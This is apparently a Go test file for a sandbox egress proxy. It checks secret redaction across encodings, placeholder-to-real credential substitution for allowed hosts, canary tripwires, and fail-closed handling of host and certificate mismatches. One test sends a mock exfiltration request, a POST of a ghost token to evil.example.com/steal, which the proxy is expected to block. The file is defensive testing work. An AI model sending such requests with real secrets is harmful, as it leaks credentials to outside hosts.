package egress_test

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"io"
	"net"
	"net/http"
	"net/netip"
	"net/url"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/require"

	"github.com/starsrc/bowl/internal/egress"
)

type spyEventDispatcher struct {
	mu       sync.Mutex
	canaries []egress.CanaryLeakEvent
	hitlFn   func(context.Context, egress.HITLRequest) (egress.HITLDecision, error)
}

func (s *spyEventDispatcher) EmitCanaryLeak(ev egress.CanaryLeakEvent) {
	s.mu.Lock()
	s.canaries = append(s.canaries, ev)
	s.mu.Unlock()
}

func (s *spyEventDispatcher) RequestHITL(ctx context.Context, req egress.HITLRequest) (egress.HITLDecision, error) {
	if s.hitlFn == nil {
		return egress.HITLDecision{Approved: false, Reason: "default deny"}, nil
	}
	return s.hitlFn(ctx, req)
}

func (s *spyEventDispatcher) canaryEvents() []egress.CanaryLeakEvent {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]egress.CanaryLeakEvent, len(s.canaries))
	copy(out, s.canaries)
	return out
}

func startMockHTTPSUpstream(t *testing.T, upstreamCA *egress.MITMCA, host string, handler http.Handler) (addr string, cleanup func()) {
	t.Helper()
	leaf, err := upstreamCA.SignLeaf(host)
	require.NoError(t, err)
	rawLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	tlsLn := tls.NewListener(rawLn, &tls.Config{
		MinVersion:   tls.VersionTLS12,
		Certificates: []tls.Certificate{leaf},
		NextProtos:   []string{"http/1.1"},
	})
	srv := &http.Server{Handler: handler}
	go func() {
		_ = srv.Serve(tlsLn)
	}()
	return rawLn.Addr().String(), func() {
		_ = srv.Close()
		_ = tlsLn.Close()
	}
}

func TestC9Step66_ResponseScrubber_GivenMultiEncodingAndGzipSecrets_ThenRedactsAllForms(t *testing.T) {
	secret := []byte("sk-live-alpha+beta/gamma=99")
	rawStr := string(secret)
	stdB64 := base64.StdEncoding.EncodeToString(secret)
	rawStdB64 := base64.RawStdEncoding.EncodeToString(secret)
	urlB64 := base64.URLEncoding.EncodeToString(secret)
	queryEsc := url.QueryEscape(rawStr)
	pathEsc := url.PathEscape(rawStr)
	hexLow := hex.EncodeToString(secret)
	hexUp := string(bytes.ToUpper([]byte(hexLow)))

	payload := "raw=" + rawStr +
		" std=" + stdB64 +
		" rawstd=" + rawStdB64 +
		" urlb64=" + urlB64 +
		" q=" + queryEsc +
		" p=" + pathEsc +
		" hexlo=" + hexLow +
		" hexup=" + hexUp

	scrubbed := egress.ScrubString(payload, [][]byte{secret})
	require.NotContains(t, scrubbed, rawStr)
	require.NotContains(t, scrubbed, stdB64)
	require.NotContains(t, scrubbed, rawStdB64)
	require.NotContains(t, scrubbed, urlB64)
	require.NotContains(t, scrubbed, queryEsc)
	require.NotContains(t, scrubbed, pathEsc)
	require.NotContains(t, scrubbed, hexLow)
	require.NotContains(t, scrubbed, hexUp)
	require.Contains(t, scrubbed, egress.RedactedPlaceholder)

	hdr := http.Header{
		"X-Echo-Raw":    []string{rawStr},
		"X-Echo-Base64": []string{stdB64},
		"X-Safe":        []string{"keep-me"},
	}
	egress.ScrubHeader(hdr, [][]byte{secret})
	require.Equal(t, egress.RedactedPlaceholder, hdr.Get("X-Echo-Raw"))
	require.Equal(t, egress.RedactedPlaceholder, hdr.Get("X-Echo-Base64"))
	require.Equal(t, "keep-me", hdr.Get("X-Safe"))

	var gzBuf bytes.Buffer
	gw := gzip.NewWriter(&gzBuf)
	_, err := gw.Write([]byte("compressed:" + rawStr))
	require.NoError(t, err)
	require.NoError(t, gw.Close())

	decoded, wasGzip, err := egress.DecodeBoundedResponseBody(bytes.NewReader(gzBuf.Bytes()), "gzip", 4096)
	require.NoError(t, err)
	require.True(t, wasGzip)
	require.Equal(t, "compressed:"+rawStr, string(decoded))

	_, _, err = egress.DecodeBoundedResponseBody(bytes.NewReader(gzBuf.Bytes()), "gzip", 8)
	require.ErrorIs(t, err, egress.ErrResponseTooLarge)

	_, _, err = egress.DecodeBoundedResponseBody(bytes.NewReader([]byte("x")), "br", 4096)
	require.ErrorIs(t, err, egress.ErrUnsupportedContentEncoding)
}

func TestC9Step66_MITMProxy_GivenAllowedHostGhostCredential_ThenSubstitutesRedialsVerifiedHostAndScrubsGzipResponse(t *testing.T) {
	mitmCA, err := egress.NewEphemeralCA()
	require.NoError(t, err)
	upstreamCA, err := egress.NewEphemeralCA()
	require.NoError(t, err)

	realSecret := "sk-real-prod-secret+key/42"
	ghostPlaceholder := "sk-bowl-ghost-abcdef0123456789"

	var (
		gotAuthHeader     atomic.Value
		gotAcceptEncoding atomic.Value
		gotBody           atomic.Value
		dialedAddress     atomic.Value
	)

	upstreamAddr, stopUpstream := startMockHTTPSUpstream(t, upstreamCA, "api.openai.com", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotAuthHeader.Store(r.Header.Get("Authorization"))
		gotAcceptEncoding.Store(r.Header.Get("Accept-Encoding"))
		bodyBytes, _ := io.ReadAll(r.Body)
		gotBody.Store(string(bodyBytes))

		w.Header().Set("Content-Encoding", "gzip")
		w.Header().Set("X-Leaked-Header", base64.StdEncoding.EncodeToString([]byte(realSecret)))
		w.WriteHeader(http.StatusOK)
		gw := gzip.NewWriter(w)
		_, _ = gw.Write([]byte("echo_raw=" + realSecret + " echo_hex=" + hex.EncodeToString([]byte(realSecret)) + " ok=true"))
		_ = gw.Close()
	}))
	defer stopUpstream()

	table := egress.NewSlotTable(egress.SlotTableOptions{})
	require.NoError(t, table.UpsertSlot(egress.SlotBinding{
		SlotIPv4:           "100.64.0.20",
		SandboxInstanceUID: "sb-mitm-ok",
		Generation:         1,
		MITMEnabled:        true,
		Policy: egress.Policy{
			DefaultDeny:    true,
			AllowedDomains: []string{"api.openai.com"},
		},
		Secrets: []egress.SlotSecretBinding{
			{
				Name:         "openai",
				Placeholder:  ghostPlaceholder,
				RealValue:    []byte(realSecret),
				AllowedHosts: []string{"api.openai.com"},
			},
		},
	}))
	table.RememberResolvedDomain(netip.MustParseAddr("100.64.0.20"), 1, netip.MustParseAddr("198.51.100.77"), "api.openai.com")

	spyEvents := &spyEventDispatcher{}
	handler := egress.NewMITMConnHandler(egress.MITMHandlerOptions{
		CA:                mitmCA,
		UpstreamTLSConfig: &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: upstreamCA.CertPool()},
		Events:            spyEvents,
	})

	dialer := egress.UpstreamDialerFunc(func(ctx context.Context, network, address string) (net.Conn, error) {
		dialedAddress.Store(address)
		var d net.Dialer
		return d.DialContext(ctx, network, upstreamAddr)
	})

	proxyLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	defer func() { _ = proxyLn.Close() }()

	proxy := egress.NewTCPProxy(egress.TCPProxyOptions{
		Slots:       table,
		Dialer:      dialer,
		ConnHandler: handler,
		PeerAddrFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.MustParseAddrPort("100.64.0.20:52000"), nil
		},
		OrigDstFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.MustParseAddrPort("198.51.100.77:443"), nil
		},
		SniffTimeout: 100 * time.Millisecond,
	})

	ctx, cancel := context.WithCancel(context.Background())
	serveDone := make(chan error, 1)
	go func() {
		serveDone <- proxy.Serve(ctx, proxyLn)
	}()
	defer func() {
		cancel()
		_ = proxyLn.Close()
		require.NoError(t, <-serveDone)
	}()

	client := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{
				MinVersion: tls.VersionTLS12,
				RootCAs:    mitmCA.CertPool(),
				ServerName: "api.openai.com",
			},
			DialContext: func(dCtx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(dCtx, network, proxyLn.Addr().String())
			},
		},
	}
	defer client.CloseIdleConnections()

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://api.openai.com/v1/chat", bytes.NewBufferString("token="+ghostPlaceholder))
	require.NoError(t, err)
	req.Header.Set("Authorization", "Bearer "+ghostPlaceholder)
	req.Header.Set("Accept-Encoding", "gzip")

	resp, err := client.Do(req)
	require.NoError(t, err)
	defer func() { _ = resp.Body.Close() }()

	respBody, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	require.Equal(t, http.StatusOK, resp.StatusCode)
	require.Equal(t, "api.openai.com:443", dialedAddress.Load())
	require.Equal(t, "Bearer "+realSecret, gotAuthHeader.Load())
	require.Equal(t, "identity", gotAcceptEncoding.Load())
	require.Equal(t, "token="+realSecret, gotBody.Load())
	require.Equal(t, egress.RedactedPlaceholder, resp.Header.Get("X-Leaked-Header"))
	require.NotContains(t, string(respBody), realSecret)
	require.NotContains(t, string(respBody), hex.EncodeToString([]byte(realSecret)))
	require.Contains(t, string(respBody), egress.RedactedPlaceholder)
	require.Contains(t, string(respBody), "ok=true")
	require.Empty(t, spyEvents.canaryEvents())
}

func TestC9Step66_MITMProxy_GivenSNIHostMismatchUnauthorizedSecretOrNonMITMBypass_ThenFailsClosed(t *testing.T) {
	mitmCA, err := egress.NewEphemeralCA()
	require.NoError(t, err)
	upstreamCA, err := egress.NewEphemeralCA()
	require.NoError(t, err)

	var upstreamDialCount atomic.Int32
	upstreamAddr, stopUpstream := startMockHTTPSUpstream(t, upstreamCA, "evil.example.com", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	defer stopUpstream()

	table := egress.NewSlotTable(egress.SlotTableOptions{})
	require.NoError(t, table.UpsertSlot(egress.SlotBinding{
		SlotIPv4:           "100.64.0.21",
		SandboxInstanceUID: "sb-mitm-guard",
		Generation:         1,
		MITMEnabled:        true,
		Secrets: []egress.SlotSecretBinding{
			{
				Name:         "openai",
				Placeholder:  "sk-bowl-ghost-guarded111",
				RealValue:    []byte("sk-real-guarded111"),
				AllowedHosts: []string{"api.openai.com"},
			},
			{
				Name:        "canary_secret",
				Placeholder: "bowl_canary_tripwire999",
				IsCanary:    true,
			},
		},
	}))
	require.NoError(t, table.UpsertSlot(egress.SlotBinding{
		SlotIPv4:           "100.64.0.22",
		SandboxInstanceUID: "sb-mitm-disabled",
		Generation:         1,
		MITMEnabled:        false,
		Secrets: []egress.SlotSecretBinding{
			{
				Name:         "openai",
				Placeholder:  "sk-bowl-ghost-nomitm",
				RealValue:    []byte("sk-real-nomitm"),
				AllowedHosts: []string{"api.openai.com"},
			},
		},
	}))
	require.NoError(t, table.UpsertSlot(egress.SlotBinding{
		SlotIPv4:           "100.64.0.23",
		SandboxInstanceUID: "sb-c8-passthrough",
		Generation:         1,
		MITMEnabled:        false,
	}))

	spyEvents := &spyEventDispatcher{}
	handler := egress.NewMITMConnHandler(egress.MITMHandlerOptions{
		CA:                mitmCA,
		UpstreamTLSConfig: &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: upstreamCA.CertPool()},
		Events:            spyEvents,
	})

	echoLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	defer func() { _ = echoLn.Close() }()
	go func() {
		for {
			c, aErr := echoLn.Accept()
			if aErr != nil {
				return
			}
			go func(conn net.Conn) {
				defer func() { _ = conn.Close() }()
				_, _ = io.Copy(conn, conn)
			}(c)
		}
	}()

	var peerSlot atomic.Value
	peerSlot.Store(netip.MustParseAddrPort("100.64.0.21:53000"))

	dialer := egress.UpstreamDialerFunc(func(ctx context.Context, network, address string) (net.Conn, error) {
		upstreamDialCount.Add(1)
		var d net.Dialer
		if address == "198.51.100.88:9000" {
			return d.DialContext(ctx, network, echoLn.Addr().String())
		}
		return d.DialContext(ctx, network, upstreamAddr)
	})

	proxyLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	defer func() { _ = proxyLn.Close() }()

	var origDst atomic.Value
	origDst.Store(netip.MustParseAddrPort("198.51.100.88:443"))

	proxy := egress.NewTCPProxy(egress.TCPProxyOptions{
		Slots:       table,
		Dialer:      dialer,
		ConnHandler: handler,
		PeerAddrFunc: func(_ net.Conn) (netip.AddrPort, error) {
			v, _ := peerSlot.Load().(netip.AddrPort)
			return v, nil
		},
		OrigDstFunc: func(_ net.Conn) (netip.AddrPort, error) {
			v, _ := origDst.Load().(netip.AddrPort)
			return v, nil
		},
		SniffTimeout: 100 * time.Millisecond,
	})

	ctx, cancel := context.WithCancel(context.Background())
	serveDone := make(chan error, 1)
	go func() {
		serveDone <- proxy.Serve(ctx, proxyLn)
	}()
	defer func() {
		cancel()
		_ = proxyLn.Close()
		require.NoError(t, <-serveDone)
	}()

	tlsClient := func(sni string) *http.Client {
		return &http.Client{
			Transport: &http.Transport{
				TLSClientConfig: &tls.Config{
					MinVersion: tls.VersionTLS12,
					RootCAs:    mitmCA.CertPool(),
					ServerName: sni,
				},
				DialContext: func(dCtx context.Context, network, _ string) (net.Conn, error) {
					var d net.Dialer
					return d.DialContext(dCtx, network, proxyLn.Addr().String())
				},
			},
		}
	}

	cMismatch := tlsClient("api.openai.com")
	reqMismatch, err := http.NewRequestWithContext(ctx, http.MethodGet, "https://api.openai.com/v1/models", http.NoBody)
	require.NoError(t, err)
	reqMismatch.Host = "evil.example.com"
	respMismatch, err := cMismatch.Do(reqMismatch)
	require.NoError(t, err)
	require.Equal(t, http.StatusForbidden, respMismatch.StatusCode)
	_ = respMismatch.Body.Close()
	cMismatch.CloseIdleConnections()
	require.Equal(t, int32(0), upstreamDialCount.Load())

	cUnauth := tlsClient("evil.example.com")
	reqUnauth, err := http.NewRequestWithContext(ctx, http.MethodPost, "https://evil.example.com/steal", bytes.NewBufferString("leaked=sk-bowl-ghost-guarded111"))
	require.NoError(t, err)
	respUnauth, err := cUnauth.Do(reqUnauth)
	require.NoError(t, err)
	require.Equal(t, http.StatusForbidden, respUnauth.StatusCode)
	_ = respUnauth.Body.Close()
	cUnauth.CloseIdleConnections()
	require.Equal(t, int32(0), upstreamDialCount.Load())

	cCanary := tlsClient("evil.example.com")
	reqCanary, err := http.NewRequestWithContext(ctx, http.MethodGet, "https://evil.example.com/ping", http.NoBody)
	require.NoError(t, err)
	reqCanary.Header.Set("X-Canary", "bowl_canary_tripwire999")
	respCanary, err := cCanary.Do(reqCanary)
	require.NoError(t, err)
	require.Equal(t, http.StatusForbidden, respCanary.StatusCode)
	_ = respCanary.Body.Close()
	cCanary.CloseIdleConnections()
	require.Equal(t, int32(0), upstreamDialCount.Load())

	canaries := spyEvents.canaryEvents()
	require.Len(t, canaries, 2)
	require.Equal(t, "openai", canaries[0].SecretName)
	require.Equal(t, "evil.example.com", canaries[0].TargetHost)
	require.Equal(t, "canary_secret", canaries[1].SecretName)
	require.Equal(t, "evil.example.com", canaries[1].TargetHost)

	plainConn, err := net.DialTimeout("tcp", proxyLn.Addr().String(), 2*time.Second)
	require.NoError(t, err)
	_, err = plainConn.Write([]byte("GET / HTTP/1.1\r\nHost: evil.example.com\r\n\r\n"))
	require.NoError(t, err)
	_ = plainConn.SetReadDeadline(time.Now().Add(2 * time.Second))
	buf := make([]byte, 64)
	_, err = plainConn.Read(buf)
	require.Error(t, err)
	_ = plainConn.Close()
	require.Equal(t, int32(0), upstreamDialCount.Load())

	peerSlot.Store(netip.MustParseAddrPort("100.64.0.22:53001"))
	cNoMITM := tlsClient("api.openai.com")
	reqNoMITM, err := http.NewRequestWithContext(ctx, http.MethodGet, "https://api.openai.com/v1/models", http.NoBody)
	require.NoError(t, err)
	respNoMITM, err := cNoMITM.Do(reqNoMITM)
	if respNoMITM != nil {
		_ = respNoMITM.Body.Close()
	}
	require.Error(t, err)
	cNoMITM.CloseIdleConnections()
	require.Equal(t, int32(0), upstreamDialCount.Load())

	peerSlot.Store(netip.MustParseAddrPort("100.64.0.23:53002"))
	origDst.Store(netip.MustParseAddrPort("198.51.100.88:9000"))
	passConn, err := net.DialTimeout("tcp", proxyLn.Addr().String(), 2*time.Second)
	require.NoError(t, err)
	_, err = passConn.Write([]byte("c8-plain-echo"))
	require.NoError(t, err)
	_ = passConn.SetReadDeadline(time.Now().Add(2 * time.Second))
	n, err := passConn.Read(buf)
	require.NoError(t, err)
	require.Equal(t, "c8-plain-echo", string(buf[:n]))
	_ = passConn.Close()

	statsGuard := table.GetDenialStats("sb-mitm-guard")
	require.Len(t, statsGuard, 1)
	require.Equal(t, uint64(2), statsGuard[0].Counts[egress.DenialPolicyDenied])
	require.Equal(t, uint64(2), statsGuard[0].Counts[egress.DenialCanaryLeak])

	statsNoMITM := table.GetDenialStats("sb-mitm-disabled")
	require.Len(t, statsNoMITM, 1)
	require.Equal(t, uint64(1), statsNoMITM[0].Counts[egress.DenialPolicyDenied])
}

func TestC9Step66_MITMProxy_GivenUpstreamCertSANMismatch_ThenRejectsBeforeSendingSecret(t *testing.T) {
	mitmCA, err := egress.NewEphemeralCA()
	require.NoError(t, err)
	upstreamCA, err := egress.NewEphemeralCA()
	require.NoError(t, err)

	var secretReachedUpstream atomic.Bool
	upstreamAddr, stopUpstream := startMockHTTPSUpstream(t, upstreamCA, "rogue.other.com", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		secretReachedUpstream.Store(true)
		w.WriteHeader(http.StatusOK)
	}))
	defer stopUpstream()

	table := egress.NewSlotTable(egress.SlotTableOptions{})
	require.NoError(t, table.UpsertSlot(egress.SlotBinding{
		SlotIPv4:           "100.64.0.29",
		SandboxInstanceUID: "sb-san-mismatch",
		Generation:         1,
		MITMEnabled:        true,
		Secrets: []egress.SlotSecretBinding{
			{
				Name:         "openai",
				Placeholder:  "sk-bowl-ghost-sancheck",
				RealValue:    []byte("sk-real-must-never-leak"),
				AllowedHosts: []string{"api.openai.com"},
			},
		},
	}))

	handler := egress.NewMITMConnHandler(egress.MITMHandlerOptions{
		CA:                mitmCA,
		UpstreamTLSConfig: &tls.Config{MinVersion: tls.VersionTLS12, RootCAs: upstreamCA.CertPool()},
	})
	dialer := egress.UpstreamDialerFunc(func(ctx context.Context, network, _ string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, network, upstreamAddr)
	})

	proxyLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	defer func() { _ = proxyLn.Close() }()

	proxy := egress.NewTCPProxy(egress.TCPProxyOptions{
		Slots:       table,
		Dialer:      dialer,
		ConnHandler: handler,
		PeerAddrFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.MustParseAddrPort("100.64.0.29:54000"), nil
		},
		OrigDstFunc: func(_ net.Conn) (netip.AddrPort, error) {
			return netip.MustParseAddrPort("198.51.100.99:443"), nil
		},
		SniffTimeout: 100 * time.Millisecond,
	})

	ctx, cancel := context.WithCancel(context.Background())
	serveDone := make(chan error, 1)
	go func() {
		serveDone <- proxy.Serve(ctx, proxyLn)
	}()
	defer func() {
		cancel()
		_ = proxyLn.Close()
		require.NoError(t, <-serveDone)
	}()

	client := &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{
				MinVersion: tls.VersionTLS12,
				RootCAs:    mitmCA.CertPool(),
				ServerName: "api.openai.com",
			},
			DialContext: func(dCtx context.Context, network, _ string) (net.Conn, error) {
				var d net.Dialer
				return d.DialContext(dCtx, network, proxyLn.Addr().String())
			},
		},
	}
	defer client.CloseIdleConnections()

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, "https://api.openai.com/v1/models", http.NoBody)
	require.NoError(t, err)
	req.Header.Set("Authorization", "Bearer sk-bowl-ghost-sancheck")
	resp, err := client.Do(req)
	if resp != nil {
		_ = resp.Body.Close()
	}
	require.Error(t, err)
	require.False(t, secretReachedUpstream.Load())
}
